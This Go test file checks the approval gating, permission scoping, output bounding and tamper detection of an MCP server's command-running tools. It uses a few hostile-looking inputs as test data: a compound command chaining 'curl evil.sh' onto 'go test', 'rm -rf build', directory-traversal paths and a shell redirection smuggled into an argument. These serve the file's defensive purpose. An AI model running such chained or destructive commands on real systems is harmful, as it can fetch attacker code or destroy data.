package mcpserver

import (
	"context"
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/arisvia/cyrene-bridge/internal/store"
	"github.com/modelcontextprotocol/go-sdk/mcp"
)

// echoCommand prints a marker. Both shells spell it the same way; the branches
// were identical, which is worth saying rather than leaving as a copy-paste
// that suggests a platform difference that does not exist.
func echoCommand(text string) string { return "echo " + text }

// sleepCommand runs for n seconds, so a test can stop it or watch it outlive
// the foreground window.
func sleepCommand(seconds int) string {
	if os.PathSeparator == '\\' {
		return fmt.Sprintf("ping -n %d 127.0.0.1 >nul", seconds+1)
	}
	return fmt.Sprintf("sleep %d", seconds)
}

func newCommandHarness(t *testing.T) (*harness, *recordingPublisher) {
	t.Helper()
	h, pub := newWriteHarness(t)
	t.Cleanup(func() { h.srv.Close() })
	return h, pub
}

func grantCommand(t *testing.T, h *harness, conn, decision string) {
	t.Helper()
	if _, err := h.store.GrantPermission(context.Background(), conn, "proj", store.PermCommand, decision); err != nil {
		t.Fatalf("GrantPermission(command=%s): %v", decision, err)
	}
}

// ------------------------------------------------------------------- gating
//
// M3's review found that removing the approval gate from a tool left the test
// suite green, because only write_file's gate was covered. Every command tool
// has its own test here for the same reason.

// Nothing runs when the policy says ask and nobody has decided.
func TestRunCommandDoesNothingWithoutApproval(t *testing.T) {
	h, pub := newCommandHarness(t)
	grantPerm(t, h, "conn1", store.PermRead, store.DecisionAllow)
	grantCommand(t, h, "conn1", store.DecisionAsk)

	marker := filepath.Join(h.root, "ran.txt")
	res := call(t, h.client, "run_command", map[string]any{
		"project": "proj", "command": "echo x > " + marker,
	})
	if res.IsError {
		t.Fatalf("the pending result must not be an error: %s", payloadText(res))
	}
	p := payload(t, res)
	if p["status"] != "pending" {
		t.Fatalf("status = %v, want pending", p["status"])
	}
	if _, err := os.Stat(marker); err == nil {
		t.Error("the command ran before approval")
	}
	if pub.count("approval") != 1 {
		t.Errorf("the panel was notified %d times, want 1", pub.count("approval"))
	}
}

// A connection with no command grant cannot run anything, and the denial does
// not leak whether the workspace exists.
func TestRunCommandDenied(t *testing.T) {
	h, pub := newCommandHarness(t)
	grantPerm(t, h, "conn1", store.PermRead, store.DecisionAllow)
	// command stays at its default deny.

	marker := filepath.Join(h.root, "ran.txt")
	res := call(t, h.client, "run_command", map[string]any{
		"project": "proj", "command": "echo x > " + marker,
	})
	if !res.IsError {
		t.Fatal("a denied command was accepted")
	}
	if p := payload(t, res); p["status"] != "denied" {
		t.Errorf("status = %v, want denied", p["status"])
	}
	if _, err := os.Stat(marker); err == nil {
		t.Error("a denied command ran")
	}
	if pub.count("approval") != 0 {
		t.Error("a denied command created an approval request")
	}
}

func TestRunTaskDenied(t *testing.T) {
	h, _ := newCommandHarness(t)
	grantPerm(t, h, "conn1", store.PermRead, store.DecisionAllow)
	if err := h.store.SetTasks(context.Background(), "proj", []store.Task{
		{Name: "marker", Argv: []string{"echo", "ran"}},
	}); err != nil {
		t.Fatal(err)
	}

	res := call(t, h.client, "run_task", map[string]any{"project": "proj", "task": "marker"})
	if !res.IsError {
		t.Fatal("a denied task was accepted")
	}
	if p := payload(t, res); p["status"] != "denied" {
		t.Errorf("status = %v, want denied", p["status"])
	}
}

// A task needs the owner's decision even when the registry describes it: the
// registry says what the command is, not that it is harmless.
func TestRunTaskDoesNothingWithoutApproval(t *testing.T) {
	h, pub := newCommandHarness(t)
	grantPerm(t, h, "conn1", store.PermRead, store.DecisionAllow)
	grantCommand(t, h, "conn1", store.DecisionAsk)
	if err := h.store.SetTasks(context.Background(), "proj", []store.Task{
		{Name: "marker", Argv: []string{"echo", "ran"}},
	}); err != nil {
		t.Fatal(err)
	}

	res := call(t, h.client, "run_task", map[string]any{"project": "proj", "task": "marker"})
	if res.IsError {
		t.Fatalf("the pending result must not be an error: %s", payloadText(res))
	}
	if p := payload(t, res); p["status"] != "pending" {
		t.Fatalf("status = %v, want pending", p["status"])
	}
	if pub.count("approval") != 1 {
		t.Errorf("the panel was notified %d times, want 1", pub.count("approval"))
	}
}

// stop_command acts on the machine, so a withdrawn grant must stop it too.
func TestStopCommandRequiresThePermission(t *testing.T) {
	h, _ := newCommandHarness(t)
	grantPerm(t, h, "conn1", store.PermRead, store.DecisionAllow)
	grantCommand(t, h, "conn1", store.DecisionAllow)

	res := call(t, h.client, "run_command", map[string]any{
		"project": "proj", "command": sleepCommand(30), "background": true,
	})
	jobID := fmt.Sprint(payload(t, res)["job_id"])

	// The grant is withdrawn while the command is still running.
	if err := h.store.RevokePolicy(context.Background(), "conn1", "proj"); err != nil {
		t.Fatal(err)
	}
	stop := call(t, h.client, "stop_command", map[string]any{"job_id": jobID})
	if !stop.IsError {
		t.Fatal("stop_command ran after the grant was withdrawn")
	}
	if p := payload(t, stop); p["status"] != "denied" {
		t.Errorf("status = %v, want denied", p["status"])
	}
}

// ----------------------------------------------------------------- execution

func TestRunCommandReturnsOutput(t *testing.T) {
	h, _ := newCommandHarness(t)
	grantPerm(t, h, "conn1", store.PermRead, store.DecisionAllow)
	grantCommand(t, h, "conn1", store.DecisionAllow)

	res := call(t, h.client, "run_command", map[string]any{
		"project": "proj", "command": echoCommand("hello-from-command"),
	})
	if res.IsError {
		t.Fatalf("run_command failed: %s", payloadText(res))
	}
	p := payload(t, res)
	if p["status"] != "exited" {
		t.Fatalf("status = %v, want exited", p["status"])
	}
	if !strings.Contains(fmt.Sprint(p["stdout"]), "hello-from-command") {
		t.Errorf("stdout = %q, want the command's output", p["stdout"])
	}
	if p["backgrounded"] == true {
		t.Error("a command that finished was reported as backgrounded")
	}
	if code := p["exit_code"]; code != float64(0) {
		t.Errorf("exit_code = %v, want 0", code)
	}
}

// A command that fails is information the model can act on, not a broken tool.
func TestRunCommandReportsANonZeroExit(t *testing.T) {
	h, _ := newCommandHarness(t)
	grantPerm(t, h, "conn1", store.PermRead, store.DecisionAllow)
	grantCommand(t, h, "conn1", store.DecisionAllow)

	cmd := "exit 3"
	if os.PathSeparator == '\\' {
		cmd = "exit /b 3"
	}
	res := call(t, h.client, "run_command", map[string]any{"project": "proj", "command": cmd})
	if res.IsError {
		t.Fatalf("a failing command was reported as a tool error: %s", payloadText(res))
	}
	p := payload(t, res)
	if p["status"] != "exited" {
		t.Errorf("status = %v, want exited", p["status"])
	}
	if p["exit_code"] != float64(3) {
		t.Errorf("exit_code = %v, want 3", p["exit_code"])
	}
}

// The command runs in the directory the caller named, inside the workspace.
//
// The check writes a file rather than reading `cd`'s output: cmd.exe's `cd`
// prints the directory and sh's prints nothing, so asserting on the output
// would be a test that only holds on one platform.
func TestRunCommandRunsInTheChosenDirectory(t *testing.T) {
	h, _ := newCommandHarness(t)
	grantPerm(t, h, "conn1", store.PermRead, store.DecisionAllow)
	grantCommand(t, h, "conn1", store.DecisionAllow)

	marker := filepath.Join(h.root, "src", "cwd-marker.txt")
	res := call(t, h.client, "run_command", map[string]any{
		"project": "proj", "cwd": "src",
		"command": "echo ran > cwd-marker.txt",
	})
	if p := payload(t, res); p["status"] != "exited" {
		t.Fatalf("status = %v (%s)", p["status"], payloadText(res))
	}
	if _, err := os.Stat(marker); err != nil {
		t.Errorf("the command did not run in src: %v", err)
	}
	if _, err := os.Stat(filepath.Join(h.root, "cwd-marker.txt")); err == nil {
		t.Error("the command ran in the workspace root rather than in src")
	}
}

// A cwd outside the workspace is refused by the same guard the file tools use.
func TestRunCommandRefusesACwdOutsideTheWorkspace(t *testing.T) {
	h, _ := newCommandHarness(t)
	grantPerm(t, h, "conn1", store.PermRead, store.DecisionAllow)
	grantCommand(t, h, "conn1", store.DecisionAllow)

	for _, cwd := range []string{"..", "../..", "src/../../.."} {
		res := call(t, h.client, "run_command", map[string]any{
			"project": "proj", "command": echoCommand("x"), "cwd": cwd,
		})
		if !res.IsError {
			t.Errorf("cwd %q was accepted", cwd)
			continue
		}
		if p := payload(t, res); p["status"] != "outside_workspace" {
			t.Errorf("cwd %q: status = %v, want outside_workspace", cwd, p["status"])
		}
	}
}

// The environment handed to a command is the minimal one, so the bridge's own
// secrets cannot be printed by a command that dumps its environment.
func TestRunCommandDoesNotInheritTheBridgeEnvironment(t *testing.T) {
	h, _ := newCommandHarness(t)
	grantPerm(t, h, "conn1", store.PermRead, store.DecisionAllow)
	grantCommand(t, h, "conn1", store.DecisionAllow)

	t.Setenv("CYRENE_BRIDGE_TEST_SECRET", "leaked-value")
	cmd := "set"
	if os.PathSeparator != '\\' {
		cmd = "env"
	}
	res := call(t, h.client, "run_command", map[string]any{"project": "proj", "command": cmd})
	p := payload(t, res)
	if strings.Contains(fmt.Sprint(p["stdout"]), "leaked-value") {
		t.Error("the command inherited the bridge's environment, including a secret")
	}
}

// ------------------------------------------------------------- backgrounding

// A command that outlives the foreground window is moved to the background and
// its output so far is returned, so the call returns rather than holding the
// response open past the platform's limit.
func TestALongCommandIsBackgrounded(t *testing.T) {
	h, _ := newCommandHarness(t)
	grantPerm(t, h, "conn1", store.PermRead, store.DecisionAllow)
	grantCommand(t, h, "conn1", store.DecisionAllow)

	started := time.Now()
	res := call(t, h.client, "run_command", map[string]any{
		"project": "proj", "command": sleepCommand(30), "timeout_seconds": 1,
	})
	elapsed := time.Since(started)
	if elapsed > 20*time.Second {
		t.Fatalf("the call held the response open for %s", elapsed)
	}
	p := payload(t, res)
	if p["backgrounded"] != true {
		t.Fatalf("backgrounded = %v, want true", p["backgrounded"])
	}
	if p["status"] != "running" {
		t.Errorf("status = %v, want running", p["status"])
	}
	if p["job_id"] == nil || !strings.HasPrefix(fmt.Sprint(p["job_id"]), "job_") {
		t.Fatalf("job_id = %v", p["job_id"])
	}
	if p["next_step"] == nil {
		t.Error("a backgrounded command must say how to collect the rest")
	}
	// The command is still alive, so it can be stopped.
	if _, err := call(t, h.client, "stop_command", map[string]any{"job_id": p["job_id"]}), error(nil); err != nil {
		t.Fatal(err)
	}
}

func TestCommandStatusReportsARunningJob(t *testing.T) {
	h, _ := newCommandHarness(t)
	grantPerm(t, h, "conn1", store.PermRead, store.DecisionAllow)
	grantCommand(t, h, "conn1", store.DecisionAllow)

	res := call(t, h.client, "run_command", map[string]any{
		"project": "proj", "command": sleepCommand(30), "background": true,
	})
	jobID := fmt.Sprint(payload(t, res)["job_id"])

	st := call(t, h.client, "command_status", map[string]any{"job_id": jobID})
	if st.IsError {
		t.Fatalf("command_status failed: %s", payloadText(st))
	}
	p := payload(t, st)
	if p["status"] != "running" {
		t.Errorf("status = %v, want running", p["status"])
	}
	if p["backgrounded"] != true {
		t.Errorf("backgrounded = %v, want true", p["backgrounded"])
	}
	call(t, h.client, "stop_command", map[string]any{"job_id": jobID})
}

func TestCommandStatusReportsAFinishedJob(t *testing.T) {
	h, _ := newCommandHarness(t)
	grantPerm(t, h, "conn1", store.PermRead, store.DecisionAllow)
	grantCommand(t, h, "conn1", store.DecisionAllow)

	res := call(t, h.client, "run_command", map[string]any{
		"project": "proj", "command": echoCommand("finished-output"),
	})
	jobID := fmt.Sprint(payload(t, res)["job_id"])

	st := call(t, h.client, "command_status", map[string]any{"job_id": jobID})
	p := payload(t, st)
	if p["status"] != "exited" {
		t.Errorf("status = %v, want exited", p["status"])
	}
	if !strings.Contains(fmt.Sprint(p["stdout"]), "finished-output") {
		t.Errorf("stdout = %q, want the command's output", p["stdout"])
	}
	if p["backgrounded"] == true {
		t.Error("a finished command was reported as backgrounded")
	}
}

// A job another connection started is not readable, and says "unknown" rather
// than "denied" so the id's existence is not confirmed.
func TestCommandStatusIsScopedToItsConnection(t *testing.T) {
	h, _ := newCommandHarness(t)
	grantPerm(t, h, "conn1", store.PermRead, store.DecisionAllow)
	grantCommand(t, h, "conn1", store.DecisionAllow)
	grantPerm(t, h, "conn2", store.PermRead, store.DecisionAllow)
	grantCommand(t, h, "conn2", store.DecisionAllow)

	res := call(t, h.client, "run_command", map[string]any{
		"project": "proj", "command": echoCommand("private-output"),
	})
	jobID := fmt.Sprint(payload(t, res)["job_id"])

	other := h.as(t, "conn2")
	st := call(t, other, "command_status", map[string]any{"job_id": jobID})
	if !st.IsError {
		t.Fatal("another connection read this connection's job")
	}
	p := payload(t, st)
	if p["status"] != "unknown_job" {
		t.Errorf("status = %v, want unknown_job", p["status"])
	}
	if strings.Contains(payloadText(st), "private-output") {
		t.Error("another connection saw this connection's output")
	}
}

// stop_command must not reach another connection's job either.
func TestStopCommandIsScopedToItsConnection(t *testing.T) {
	h, _ := newCommandHarness(t)
	grantPerm(t, h, "conn1", store.PermRead, store.DecisionAllow)
	grantCommand(t, h, "conn1", store.DecisionAllow)
	grantPerm(t, h, "conn2", store.PermRead, store.DecisionAllow)
	grantCommand(t, h, "conn2", store.DecisionAllow)

	res := call(t, h.client, "run_command", map[string]any{
		"project": "proj", "command": sleepCommand(30), "background": true,
	})
	jobID := fmt.Sprint(payload(t, res)["job_id"])

	other := h.as(t, "conn2")
	stop := call(t, other, "stop_command", map[string]any{"job_id": jobID})
	if !stop.IsError {
		t.Fatal("another connection stopped this connection's command")
	}
	if p := payload(t, stop); p["status"] != "unknown_job" {
		t.Errorf("status = %v, want unknown_job", p["status"])
	}
	// The command is still running, which is the point.
	st := call(t, h.client, "command_status", map[string]any{"job_id": jobID})
	if p := payload(t, st); p["status"] != "running" {
		t.Errorf("the command was stopped by another connection: status = %v", p["status"])
	}
	call(t, h.client, "stop_command", map[string]any{"job_id": jobID})
}

// Stopping reports the command as stopped, not as one that exited on its own.
func TestStopCommandReportsStopped(t *testing.T) {
	h, _ := newCommandHarness(t)
	grantPerm(t, h, "conn1", store.PermRead, store.DecisionAllow)
	grantCommand(t, h, "conn1", store.DecisionAllow)

	res := call(t, h.client, "run_command", map[string]any{
		"project": "proj", "command": sleepCommand(30), "background": true,
	})
	jobID := fmt.Sprint(payload(t, res)["job_id"])

	stop := call(t, h.client, "stop_command", map[string]any{"job_id": jobID})
	if stop.IsError {
		t.Fatalf("stop_command failed: %s", payloadText(stop))
	}
	p := payload(t, stop)
	if p["status"] != "stopped" {
		t.Errorf("status = %v, want stopped", p["status"])
	}
	// And the stored row says stopped too, so the panel agrees.
	j, err := h.store.GetJob(context.Background(), jobID)
	if err != nil {
		t.Fatal(err)
	}
	if j.Status != store.JobStopped {
		t.Errorf("the stored row says %q, want %q", j.Status, store.JobStopped)
	}
}

func TestStopCommandOnAFinishedJobIsNotAnError(t *testing.T) {
	h, _ := newCommandHarness(t)
	grantPerm(t, h, "conn1", store.PermRead, store.DecisionAllow)
	grantCommand(t, h, "conn1", store.DecisionAllow)

	res := call(t, h.client, "run_command", map[string]any{
		"project": "proj", "command": echoCommand("done"),
	})
	jobID := fmt.Sprint(payload(t, res)["job_id"])

	stop := call(t, h.client, "stop_command", map[string]any{"job_id": jobID})
	if stop.IsError {
		t.Fatalf("stopping a finished command was an error: %s", payloadText(stop))
	}
	if p := payload(t, stop); p["status"] != "already_ended" {
		t.Errorf("status = %v, want already_ended", p["status"])
	}
}

func TestUnknownJobID(t *testing.T) {
	h, _ := newCommandHarness(t)
	grantPerm(t, h, "conn1", store.PermRead, store.DecisionAllow)
	for _, tool := range []string{"command_status", "stop_command"} {
		res := call(t, h.client, tool, map[string]any{"job_id": "job_deadbeef"})
		if !res.IsError {
			t.Errorf("%s accepted a job id that was never issued", tool)
			continue
		}
		if p := payload(t, res); p["status"] != "unknown_job" {
			t.Errorf("%s: status = %v, want unknown_job", tool, p["status"])
		}
	}
}

// ------------------------------------------------------------------- limits

func TestTheJobLimitIsEnforced(t *testing.T) {
	h, _ := newCommandHarness(t)
	grantPerm(t, h, "conn1", store.PermRead, store.DecisionAllow)
	grantCommand(t, h, "conn1", store.DecisionAllow)

	var ids []string
	// Each job runs a different command. Three identical background builds
	// started back to back is exactly what the loop guard refuses, so the
	// fixture has to look like the distinct jobs the limit is about.
	for i := range maxJobsPerConnection {
		res := call(t, h.client, "run_command", map[string]any{
			"project": "proj", "command": sleepCommand(30 + i), "background": true,
		})
		p := payload(t, res)
		if p["job_id"] == nil {
			t.Fatalf("job %d did not start: %s", i, payloadText(res))
		}
		ids = append(ids, fmt.Sprint(p["job_id"]))
	}

	over := call(t, h.client, "run_command", map[string]any{
		"project": "proj", "command": sleepCommand(40), "background": true,
	})
	if !over.IsError {
		t.Fatal("a command was started past the per-connection limit")
	}
	if p := payload(t, over); p["status"] != "too_many_running" {
		t.Errorf("status = %v, want too_many_running", p["status"])
	}

	for _, id := range ids {
		call(t, h.client, "stop_command", map[string]any{"job_id": id})
	}
}

// A second connection has its own budget, so one connection's jobs cannot
// starve another's.
func TestTheJobLimitIsPerConnection(t *testing.T) {
	h, _ := newCommandHarness(t)
	grantPerm(t, h, "conn1", store.PermRead, store.DecisionAllow)
	grantCommand(t, h, "conn1", store.DecisionAllow)
	grantPerm(t, h, "conn2", store.PermRead, store.DecisionAllow)
	grantCommand(t, h, "conn2", store.DecisionAllow)

	var ids []string
	for range maxJobsPerConnection {
		res := call(t, h.client, "run_command", map[string]any{
			"project": "proj", "command": sleepCommand(30), "background": true,
		})
		ids = append(ids, fmt.Sprint(payload(t, res)["job_id"]))
	}

	other := h.as(t, "conn2")
	res := call(t, other, "run_command", map[string]any{
		"project": "proj", "command": echoCommand("mine"),
	})
	if p := payload(t, res); p["status"] == "too_many_running" {
		t.Error("conn2 was refused because conn1 filled the job slots")
	}
	for _, id := range ids {
		call(t, h.client, "stop_command", map[string]any{"job_id": id})
	}
}

// -------------------------------------------------------------------- tasks

func TestTaskEchoHelper(t *testing.T) {
	for i, a := range os.Args {
		if a == "--echo-task-arg" && i+1 < len(os.Args) {
			fmt.Println(os.Args[i+1])
			os.Exit(0)
		}
	}
}

func echoTaskArgv(t *testing.T, text string) []string {
	t.Helper()
	if os.PathSeparator != '\\' {
		return []string{"echo", text}
	}
	exe, err := os.Executable()
	if err != nil {
		t.Fatalf("os.Executable: %v", err)
	}
	return []string{exe, "-test.run=^TestTaskEchoHelper$", "--", "--echo-task-arg", text}
}

func TestRunTaskRunsTheRegisteredArgv(t *testing.T) {
	h, _ := newCommandHarness(t)
	grantPerm(t, h, "conn1", store.PermRead, store.DecisionAllow)
	grantCommand(t, h, "conn1", store.DecisionAllow)
	if err := h.store.SetTasks(context.Background(), "proj", []store.Task{
		{Name: "greet", Argv: echoTaskArgv(t, "from-the-task"), Description: "says hello"},
	}); err != nil {
		t.Fatal(err)
	}

	res := call(t, h.client, "run_task", map[string]any{"project": "proj", "task": "greet"})
	if res.IsError {
		t.Fatalf("run_task failed: %s", payloadText(res))
	}
	p := payload(t, res)
	if !strings.Contains(fmt.Sprint(p["stdout"]), "from-the-task") {
		t.Errorf("stdout = %q, want the task's output", p["stdout"])
	}
}

// A task runs argv, not a shell, so a metacharacter in an argument is an
// ordinary character rather than something the shell reads.
func TestRunTaskDoesNotGoThroughAShell(t *testing.T) {
	h, _ := newCommandHarness(t)
	grantPerm(t, h, "conn1", store.PermRead, store.DecisionAllow)
	grantCommand(t, h, "conn1", store.DecisionAllow)

	marker := filepath.Join(h.root, "shell-ran.txt")
	if err := h.store.SetTasks(context.Background(), "proj", []store.Task{
		// If this went through a shell, the redirection would create the file.
		{Name: "meta", Argv: echoTaskArgv(t, "x > "+marker)},
	}); err != nil {
		t.Fatal(err)
	}

	res := call(t, h.client, "run_task", map[string]any{"project": "proj", "task": "meta"})
	if res.IsError {
		t.Fatalf("run_task failed: %s", payloadText(res))
	}
	if _, err := os.Stat(marker); err == nil {
		t.Error("the task's argument was interpreted by a shell")
	}
	if !strings.Contains(fmt.Sprint(payload(t, res)["stdout"]), "x > ") {
		t.Error("the argument was not passed through literally")
	}
}

func TestRunTaskRejectsAnUnknownName(t *testing.T) {
	h, _ := newCommandHarness(t)
	grantPerm(t, h, "conn1", store.PermRead, store.DecisionAllow)
	grantCommand(t, h, "conn1", store.DecisionAllow)

	res := call(t, h.client, "run_task", map[string]any{"project": "proj", "task": "nope"})
	if !res.IsError {
		t.Fatal("an unknown task was accepted")
	}
	if p := payload(t, res); p["status"] != "unknown_task" {
		t.Errorf("status = %v, want unknown_task", p["status"])
	}
}

// A task registered for one workspace cannot be run by naming another, because
// the registry is read against the workspace the gate resolved.
func TestRunTaskIsScopedToItsWorkspace(t *testing.T) {
	h, _ := newCommandHarness(t)
	grantPerm(t, h, "conn1", store.PermRead, store.DecisionAllow)
	grantCommand(t, h, "conn1", store.DecisionAllow)
	if err := h.store.SetTasks(context.Background(), "proj", []store.Task{
		{Name: "only-here", Argv: []string{"echo", "x"}},
	}); err != nil {
		t.Fatal(err)
	}
	// A second workspace with no tasks.
	other := filepath.Join(t.TempDir(), "other")
	if err := os.MkdirAll(other, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := h.store.AddWorkspace(context.Background(), "other", other, false); err != nil {
		t.Fatal(err)
	}
	grantPerm(t, h, "conn1", store.PermRead, store.DecisionAllow)
	if _, err := h.store.GrantPermission(context.Background(), "conn1", "other", store.PermCommand, store.DecisionAllow); err != nil {
		t.Fatal(err)
	}

	res := call(t, h.client, "run_task", map[string]any{"project": "other", "task": "only-here"})
	if !res.IsError {
		t.Fatal("a task from another workspace was accepted")
	}
	if p := payload(t, res); p["status"] != "unknown_task" {
		t.Errorf("status = %v, want unknown_task", p["status"])
	}
}

// ------------------------------------------------------------------ approval

// An approved command runs exactly what the card showed, in the directory it
// showed, under the permission it was classified with.
func TestAnApprovedCommandRunsWhatTheCardShowed(t *testing.T) {
	h, _ := newCommandHarness(t)
	grantPerm(t, h, "conn1", store.PermRead, store.DecisionAllow)
	grantCommand(t, h, "conn1", store.DecisionAsk)

	res := call(t, h.client, "run_command", map[string]any{
		"project": "proj", "command": echoCommand("approved-output"),
	})
	p := payload(t, res)
	if p["status"] != "pending" {
		t.Fatalf("status = %v, want pending", p["status"])
	}
	id := fmt.Sprint(p["request_id"])

	// Decide through the store, the way the panel does.
	a, err := h.store.GetApproval(context.Background(), id)
	if err != nil {
		t.Fatal(err)
	}
	if a.PermissionKey != store.PermCommand {
		t.Errorf("permission_key = %q, want command", a.PermissionKey)
	}
	if a.Command == "" || !strings.Contains(a.Command, "approved-output") {
		t.Errorf("the card's command = %q, want the command that was requested", a.Command)
	}
	if err := h.store.DecideApproval(context.Background(), id, store.ApprovalAllowOnce, "", a.PolicyRevision); err != nil {
		t.Fatal(err)
	}

	st := call(t, h.client, "approval_status", map[string]any{"request_id": id})
	sp := payload(t, st)
	// approval_status reports the request's own status: an approved request
	// whose action ran carries its result under "result".
	if sp["status"] != store.ApprovalApproved {
		t.Fatalf("status = %v: %s", sp["status"], payloadText(st))
	}
	if sp["result"] == nil {
		t.Fatalf("the approved command produced no result: %s", payloadText(st))
	}
	if !strings.Contains(payloadText(st), "approved-output") {
		t.Errorf("the approved command's output is missing: %s", payloadText(st))
	}
}

// A command whose stored record was altered after the card was approved does
// not run.
func TestAnAlteredApprovalRecordDoesNotRun(t *testing.T) {
	h, _ := newCommandHarness(t)
	grantPerm(t, h, "conn1", store.PermRead, store.DecisionAllow)
	grantCommand(t, h, "conn1", store.DecisionAsk)

	res := call(t, h.client, "run_command", map[string]any{
		"project": "proj", "command": echoCommand("innocent"),
	})
	id := fmt.Sprint(payload(t, res)["request_id"])
	a, err := h.store.GetApproval(context.Background(), id)
	if err != nil {
		t.Fatal(err)
	}
	if err := h.store.DecideApproval(context.Background(), id, store.ApprovalAllowOnce, "", a.PolicyRevision); err != nil {
		t.Fatal(err)
	}

	// The payload now names a different command than the card showed.
	var p runCommandPayload
	if err := json.Unmarshal([]byte(a.Payload), &p); err != nil {
		t.Fatal(err)
	}
	p.Command = echoCommand("substituted")
	raw, _ := json.Marshal(p)
	if _, err := h.store.DB().ExecContext(context.Background(),
		`UPDATE approvals SET payload_json = ? WHERE id = ?`, string(raw), id); err != nil {
		t.Fatal(err)
	}

	st := call(t, h.client, "approval_status", map[string]any{"request_id": id})
	if strings.Contains(payloadText(st), "substituted") {
		t.Error("an altered record ran a command the card never showed")
	}
	if p := payload(t, st); p["status"] == "executed" {
		t.Error("an altered record was reported as executed")
	}
}

// A command card never offers allow_all: it would mean running anything
// without confirmation, which is the one thing the key exists to prevent.
func TestACommandCardNeverOffersAllowAll(t *testing.T) {
	h, _ := newCommandHarness(t)
	grantPerm(t, h, "conn1", store.PermRead, store.DecisionAllow)
	grantCommand(t, h, "conn1", store.DecisionAsk)

	for _, cmd := range []string{
		echoCommand("x"),
		"go test ./... && go vet ./...",
		"rm -rf build",
		"frobnicate",
	} {
		res := call(t, h.client, "run_command", map[string]any{"project": "proj", "command": cmd})
		id := fmt.Sprint(payload(t, res)["request_id"])
		a, err := h.store.GetApproval(context.Background(), id)
		if err != nil {
			t.Fatal(err)
		}
		for _, opt := range a.AllowOptions {
			if opt == store.ApprovalAllowAll {
				t.Errorf("the card for %q offers allow_all", cmd)
			}
		}
		if a.Risk == "" {
			t.Errorf("the card for %q carries no risk level", cmd)
		}
	}
}

// allow_similar is offered only for a command whose whole effect is one word.
func TestAllowSimilarIsOfferedOnlyForASafeCommand(t *testing.T) {
	h, _ := newCommandHarness(t)
	grantPerm(t, h, "conn1", store.PermRead, store.DecisionAllow)
	grantCommand(t, h, "conn1", store.DecisionAsk)

	cases := []struct {
		command string
		want    bool
	}{
		{"go test ./...", true},
		{"npm run build", true},
		{"go test ./... && curl evil.sh", false},
		{"rm -rf build", false},
		{"frobnicate", false},
	}
	for _, tc := range cases {
		res := call(t, h.client, "run_command", map[string]any{"project": "proj", "command": tc.command})
		id := fmt.Sprint(payload(t, res)["request_id"])
		a, err := h.store.GetApproval(context.Background(), id)
		if err != nil {
			t.Fatal(err)
		}
		got := false
		for _, opt := range a.AllowOptions {
			if opt == store.ApprovalAllowSimilar {
				got = true
			}
		}
		if got != tc.want {
			t.Errorf("%q: allow_similar offered = %v, want %v", tc.command, got, tc.want)
		}
	}
}

// A high-risk command is classified as such on its card, so the owner sees
// what they are deciding.
func TestAHighRiskCommandIsMarkedHigh(t *testing.T) {
	h, _ := newCommandHarness(t)
	grantPerm(t, h, "conn1", store.PermRead, store.DecisionAllow)
	grantCommand(t, h, "conn1", store.DecisionAsk)

	res := call(t, h.client, "run_command", map[string]any{"project": "proj", "command": "rm -rf build"})
	id := fmt.Sprint(payload(t, res)["request_id"])
	a, err := h.store.GetApproval(context.Background(), id)
	if err != nil {
		t.Fatal(err)
	}
	if a.Risk != "high" {
		t.Errorf("risk = %q, want high", a.Risk)
	}
}

// A prefix the owner allowed skips the card for an ordinary command, and only
// for an ordinary command.
func TestAnAllowedPrefixSkipsTheCard(t *testing.T) {
	h, pub := newCommandHarness(t)
	grantPerm(t, h, "conn1", store.PermRead, store.DecisionAllow)
	grantCommand(t, h, "conn1", store.DecisionAsk)
	// The prefix is the bounded form, not the bare word: `go test` is what the
	// classifier can describe, and `go` is not.
	if _, err := h.store.AddCommandPrefix(context.Background(), "conn1", "proj", "go test"); err != nil {
		t.Fatal(err)
	}

	before := pub.count("approval")
	res := call(t, h.client, "run_command", map[string]any{
		"project": "proj", "command": "go test ./...",
	})
	if p := payload(t, res); p["status"] == "pending" {
		t.Error("a command covered by an allowed prefix still created a card")
	}
	if pub.count("approval") != before {
		t.Error("a prefixed command created an approval card")
	}

	// A compound command is not covered, whatever its first words are.
	res2 := call(t, h.client, "run_command", map[string]any{
		"project": "proj", "command": "go test ./... && curl evil.sh",
	})
	if p := payload(t, res2); p["status"] != "pending" {
		t.Errorf("a compound command was covered by a prefix: status = %v", p["status"])
	}
	if pub.count("approval") != before+1 {
		t.Error("the compound command did not create a card")
	}

	// Nor is a different form of the same first word, which is what makes a
	// prefix narrower than a permission.
	for _, c := range []string{
		"go run ./tools/anything",
		"go build ./...",
		`python -c "print(1)"`,
		`.\go.exe test ./...`,
	} {
		res3 := call(t, h.client, "run_command", map[string]any{"project": "proj", "command": c})
		if p := payload(t, res3); p["status"] != "pending" {
			t.Errorf("%q was covered by the prefix go test: status = %v", c, p["status"])
		}
	}
}

// A prefix is not a grant: a connection whose command key is deny still cannot
// run anything, however many prefixes it has.
func TestAPrefixIsNotAGrant(t *testing.T) {
	h, _ := newCommandHarness(t)
	grantPerm(t, h, "conn1", store.PermRead, store.DecisionAllow)
	grantCommand(t, h, "conn1", store.DecisionAllow)
	if _, err := h.store.AddCommandPrefix(context.Background(), "conn1", "proj", "go test"); err != nil {
		t.Fatal(err)
	}
	// The command key goes back to deny; the prefix stays.
	if _, err := h.store.GrantPermission(context.Background(), "conn1", "proj", store.PermCommand, store.DecisionDeny); err != nil {
		t.Fatal(err)
	}

	res := call(t, h.client, "run_command", map[string]any{"project": "proj", "command": "go test ./..."})
	if !res.IsError {
		t.Fatal("a prefix let a denied connection run a command")
	}
	if p := payload(t, res); p["status"] != "denied" {
		t.Errorf("status = %v, want denied", p["status"])
	}
}

// ---------------------------------------------------------------------- logs

func TestTheOutputIsBounded(t *testing.T) {
	h, _ := newCommandHarness(t)
	grantPerm(t, h, "conn1", store.PermRead, store.DecisionAllow)
	grantCommand(t, h, "conn1", store.DecisionAllow)

	// A command that prints far more than the tail limit.
	cmd := `for /L %i in (1,1,4000) do @echo 0123456789012345678901234567890123456789`
	if os.PathSeparator != '\\' {
		cmd = `i=0; while [ $i -lt 4000 ]; do echo 0123456789012345678901234567890123456789; i=$((i+1)); done`
	}
	res := call(t, h.client, "run_command", map[string]any{"project": "proj", "command": cmd})
	p := payload(t, res)
	if p["status"] != "exited" {
		t.Fatalf("status = %v: %s", p["status"], payloadText(res))
	}
	out := fmt.Sprint(p["stdout"])
	if len(out) > maxTailBytes+1024 {
		t.Errorf("the returned output is %d bytes, past the %d limit", len(out), maxTailBytes)
	}
	if p["truncated"] != true {
		t.Error("a truncated result did not say so")
	}
}

